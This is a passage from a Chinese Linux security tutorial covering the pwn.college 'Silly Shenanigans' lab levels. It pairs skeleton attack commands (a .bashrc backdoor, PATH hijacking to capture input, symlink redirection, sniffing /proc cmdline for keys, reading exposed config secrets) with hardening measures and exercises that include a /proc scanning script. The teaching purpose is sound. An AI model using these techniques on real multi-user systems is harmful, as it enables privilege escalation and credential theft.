> 3. **禁止用 `--password` / `--key` 传参**：工具设计时应支持从受保护文件读取（如 `--key-file`）、从标准输入读取（如 `--password-stdin`），或直接由进程内部调用 `os.environ.get("API_KEY")` 读取环境变量。

---

> [!TIP]
> **逆向视角衔接（三）：动态逆向利器 `pspy` 与硬编码配置审计**
> 1. **无特权监控黑盒程序子进程（`pspy` 原理）**：你在第 5 关写的那行 `while true; do ps aux; done` 轮询循环，正是安全圈著名开源工具 **`pspy`**（无 root 权限监控 Linux 进程事件）的核心思想！在逆向一个带壳脚本、复杂安装器或定时任务时，如果你看不清它在底层到底拼出了哪条解压/解密命令，直接挂起 `/proc` 进程监控器，往往一秒就能抓到它解码后传给子进程的真实明文参数！
> 2. **固件与软件逆向中的配置信息收集**：当你用 `binwalk` 解包路由器固件或分析一个 Linux 闭源服务包时，最先扫一遍里面的隐藏配置文件（`.bashrc`、`.env`、`.conf`、`*.ini`、`/etc/` 下定制脚本）和默认权限设置，往往比一上来就硬啃几万行汇编能快十倍定位到核心认证逻辑与调试后门。

---

## 五、本模块 6 关通关速查与防御对照表

强烈建议你现在就打开 [pwn.college — Silly Shenanigans](https://pwn.college/linux-luminarium/shenanigans/)，把这 6 个循序渐进的关卡全部亲手打通。下面这张总表既能帮你复盘每关的关键思路，也整理了真实 Linux 运维与开发中对应的防线：

| 关卡 | 官方关卡名称 | 暴露的 Linux 系统机制 | 靶场验证骨架命令 | 生产环境防御加固方案 |
| :---: | :--- | :--- | :--- | :--- |
| **1** | **Bashrc Backdoor** | Bash 启动自动执行 `~/.bashrc` | `echo 'cat /flag' >> /home/zardus/.bashrc` → `/challenge/victim` | 严格确保 `~/.bashrc`、`~/.profile` 仅属主可写（`chmod 644` 或 `600`） |
| **2** | **Sniffing Input** | `.bashrc` 修改 `$PATH` 影响命令查找顺序 | `/tmp/mybin/flag_checker` 打印 `Type the flag` 后读取 stdin → `chmod a+rx` → `PATH` 前置 → `/challenge/victim` | 启动脚本禁非属主写入；关键脚本调用系统工具时优先使用绝对路径（如 `/usr/bin/...`） |
| **3** | **Overshared Directories** | 父目录 `w` 权限允许删除/重建其中的只读文件 | `mv` 移走原 `.bashrc` → 拷贝重建属主为 `hacker` 的新 `.bashrc` 并追加命令 → `/challenge/victim` | 禁止对家目录或敏感目录设 `chmod a+w`；必要共享目录必须加粘滞位 `chmod +t` |
| **4** | **Tricky Linking** | 全局可写无粘滞位目录中的符号链接重定向写入 | `rm -f /tmp/collab/evil-commands.txt` → `ln -s /home/zardus/.bashrc /tmp/collab/evil-commands.txt` → 连跑两次 `/challenge/victim` | 共享目录启用粘滞位 `+t` + 确认内核 `fs.protected_symlinks = 1`；程序打开文件使用 `O_NOFOLLOW` |
| **5** | **Sniffing Process Arguments** | `/proc/<pid>/cmdline` 默认全用户可读 | `while true; do ps -ef \| grep "[z]ardus"; done` 配合 `/challenge/victim` 抓拍命令行参数 | 严禁在命令行传参携带密钥；改用 stdin、进程内读环境变量或 `600` 配置文件；服务器可考虑 procfs `hidepid=2` |
| **6** | **Snooping on Configurations** | 默认 `umask` 使配置文件全局可读（`644`） | `cat /home/zardus/.bashrc` 提取 `FLAG_GETTER_API_KEY` → `flag_getter --key <KEY>` | 含密钥文件一律 `chmod 600`；用户家目录收紧为 `chmod 700` |

---

## 课后动手小练习

### 练习 1：目录权限与粘滞位的“反直觉”审计

假设某台多用户 Linux 服务器上有以下两个目录及其内部文件（当前你是普通用户 `bob`，既不是 `alice` 也不是 `root`）：

```text
目录 A：drwxrwxrwx  alice alice  /srv/share_a
文件 A：-r--r--r--  alice alice  /srv/share_a/config.txt

目录 B：drwxrwxrwt  root  root   /srv/share_b
文件 B：-r--r--r--  alice alice  /srv/share_b/config.txt
```

请回答：
1. 用户 `bob` 能否通过 `echo "test" >> /srv/share_a/config.txt` 直接修改文件 A 的内容？能否通过 `rm -f /srv/share_a/config.txt` 删除文件 A？为什么？
2. 用户 `bob` 能否删除目录 B 里的文件 B？权限串末尾的 **`t`** 起到了什么作用？
3. 写出一条 `find` 命令，快速审计整台 Linux 主机 `/srv` 目录下所有**全局可写（other 可写）但没有设置粘滞位**的危险目录。

<details>
<summary>点击查看参考答案与解析</summary>

1. **目录 A 中的操作结果**：
   - `echo "test" >> /srv/share_a/config.txt`：**失败（Permission denied）**。向已存在文件写入内容时，内核检查的是文件自身 inode 的写权限，而 `config.txt` 的权限是 `-r--r--r--`，对 `bob` 不可写。
   - `rm -f /srv/share_a/config.txt`：**成功！** 删除文件修改的是父目录 `/srv/share_a` 中的目录项（dentry）列表，而非原文件数据块。目录 A 权限为 `drwxrwxrwx`（全局可写且无粘滞位），内核允许 `bob` 删除甚至原地重建同名文件。
2. **目录 B 中的操作结果**：
   - **不能删除（Operation not permitted）**。目录 B 权限末尾的小写 **`t`** 代表**粘滞位（Sticky Bit）**且目录同时具备 `x` 权限。在启用粘滞位的目录中，哪怕 `bob` 拥有目录写权限，内核也只允许文件属主（`alice`）、目录属主（`root`）或超级用户删除/重命名该文件。
3. **安全审计 `find` 命令**：

```bash
# 查找 /srv 下所有目录（-type d），满足全局可写（-perm -0002）且未设置粘滞位（! -perm -1000）
find /srv -type d -perm -0002 ! -perm -1000 -ls 2>/dev/null
```

这条命令在真实的 Linux 主机安全基线巡检与提权审计中非常高频，建议熟记 `-perm -0002`（other 写位）和 `-perm -1000`（粘滞位）这两个八进制权限掩码。

</details>

### 练习 2：剖析符号链接重定向与内核防护条件

某台测试主机上有一个每天自动以管理员身份运行的清理脚本片段：

```bash
#!/bin/bash
echo "cleanup done at $(date)" >> /var/tmp/team_drop/status.log
```

已知目录 `/var/tmp/team_drop` 的权限为 `drwxrwxrwx`（属主为 `root`），内核参数 `fs.protected_symlinks = 1`。请回答：
1. 为什么即使内核开启了 `fs.protected_symlinks = 1`，把 `/var/tmp/team_drop/status.log` 替换成指向 `/etc/some_target` 的符号链接，依然可能触发重定向写入？
2. 给出**两种互补的修复措施**（分别从目录权限层和脚本/代码编写层），彻底消除这个风险。

<details>
<summary>点击查看参考答案与解析</summary>

1. **原因解析**：
   - Linux 内核的 `fs.protected_symlinks = 1` 仅在**同时具备粘滞位（Sticky Bit）且全局可写**的目录中生效！
   - 题目中 `/var/tmp/team_drop` 的权限是 `drwxrwxrwx`（末尾是 `x` 而不是 `t`，**未设置粘滞位**），因此没有命中内核的保护条件；任何本地用户都可以删除原有 `status.log` 并放置符号链接，让高权限脚本跟随软链接写入目标路径。
2. **两种互补的修复措施**：
   - **目录权限层**：收回不必要的全局写权限，改用专用用户组授权（例如 `chmod 750 /var/tmp/team_drop`），或者若必须保留公共写入，则立即加上粘滞位 `chmod +t /var/tmp/team_drop` 以激活内核 `fs.protected_symlinks` 防护。
   - **程序与日志存放层**：特权脚本绝不应把日志写进普通用户可控的共享目录中，应直接写入仅限管理员可写的私有日志目录（如 `/var/log/my_cleanup/status.log`，目录权限 `750` 或 `700`）；如果是 C/Python 程序打开文件，还可以配合 `os.O_NOFOLLOW` 标志显式拒绝跟随符号链接。

</details>

### 练习 3：逆向热身实战——用 Python 亲手读取 `/proc/<pid>/cmdline` 验证进程参数可见性

在不调用外部 `ps` 命令的前提下，编写一个简短的 Python 脚本 `/tmp/proc_demo.py`，完成一个完全安全可控的本地自测实验：
1. 用 `subprocess.Popen` 启动一个存活 1 秒的本机测试子进程：`["python3", "-c", "import time; time.sleep(1.0)", "--api-key", "demo-token-2026"]`；
2. 立即扫描 Linux 的 `/proc` 目录，遍历所有纯数字子目录（即当前所有进程的 PID），读取 `/proc/<pid>/cmdline` 并将空字节 `\x00` 还原为参数列表；
3. 自动捕获刚才启动的子进程 PID 与完整命令行参数并打印出来，验证为何命令行参数对系统内其他进程完全透明；
4. 实验结束后删除 `/tmp/proc_demo.py`。

<details>
<summary>点击查看参考答案与解析</summary>

将以下完整代码写入 `/tmp/proc_demo.py` 并运行：

```python
#!/usr/bin/env python3
"""本地自测：直接读取 /proc/<pid>/cmdline 观察进程命令行参数的公开可见性"""
import os
import subprocess
import time

# 1. 启动一个仅存活 1 秒的模拟子进程，并在命令行中携带示例参数
child = subprocess.Popen(
    ["python3", "-c", "import time; time.sleep(1.0)", "--api-key", "demo-token-2026"]
)

captured = set()
deadline = time.time() + 1.2

# 2. 在短暂时间窗口内高频轮询 /proc 下的所有进程目录
while time.time() < deadline:
    for entry in os.listdir("/proc"):
        # 只处理纯数字目录名（每个数字目录对应一个正在运行的 PID）
        if not entry.isdigit():
            continue
        # 跳过当前监控脚本自身，避免误匹配
        if entry == str(os.getpid()):
            continue

        cmdline_path = f"/proc/{entry}/cmdline"
        try:
            with open(cmdline_path, "rb") as f:
                raw = f.read()
        except OSError:
            # 进程可能在遍历间隙已经退出，或无权访问，安全忽略即可
            continue

        if not raw:
            continue

        # 3. /proc/<pid>/cmdline 中的各参数以空字节 \x00 分隔，拆分为列表
        argv = [
            part.decode("utf-8", errors="replace")
            for part in raw.rstrip(b"\x00").split(b"\x00")
        ]

        # 4. 筛选包含示例标志 "--api-key" 的进程并记录
        if "--api-key" in argv:
            captured.add((entry, " ".join(argv)))

    if captured:
        break
    time.sleep(0.02)

# 等待测试子进程自然退出，避免留下僵尸进程
child.wait()

for pid, full_cmd in captured:
    print(f"[+] 从 /proc/{pid}/cmdline 捕获到完整命令行: {full_cmd}")
```

在终端中运行并清理实验脚本：

```bash
# 运行自测脚本
python3 /tmp/proc_demo.py

# 清理临时文件
rm -f /tmp/proc_demo.py
```

**典型终端输出**：

```text
[+] 从 /proc/26806/cmdline 捕获到完整命令行: python3 -c import time; time.sleep(1.0) --api-key demo-token-2026
```

通过这短短几十行纯标准库 Python 代码，你亲手复现了 `ps` 与进程监控工具 `pspy` 最核心的数据采集原理！以后做 Linux 逆向分析时，遇到任何会拉起短命子进程的黑盒程序，你都可以随时改造这段脚本来精准抓拍子进程的完整参数列表。

</details>

<!-- NEXT_STEP_NAV_START -->
---

> ⬅️ 上一课：[Pondering PATH（深入剖析环境变量 PATH 与命令劫持）](./17-dojo-pondering-path.md) ｜ 📖 [本课目录](./README.md) ｜ ➡️ 下一课：[Daring Destruction（高危破坏命令、资源耗尽与“删根”后求生）](./19-dojo-daring-destruction.md)
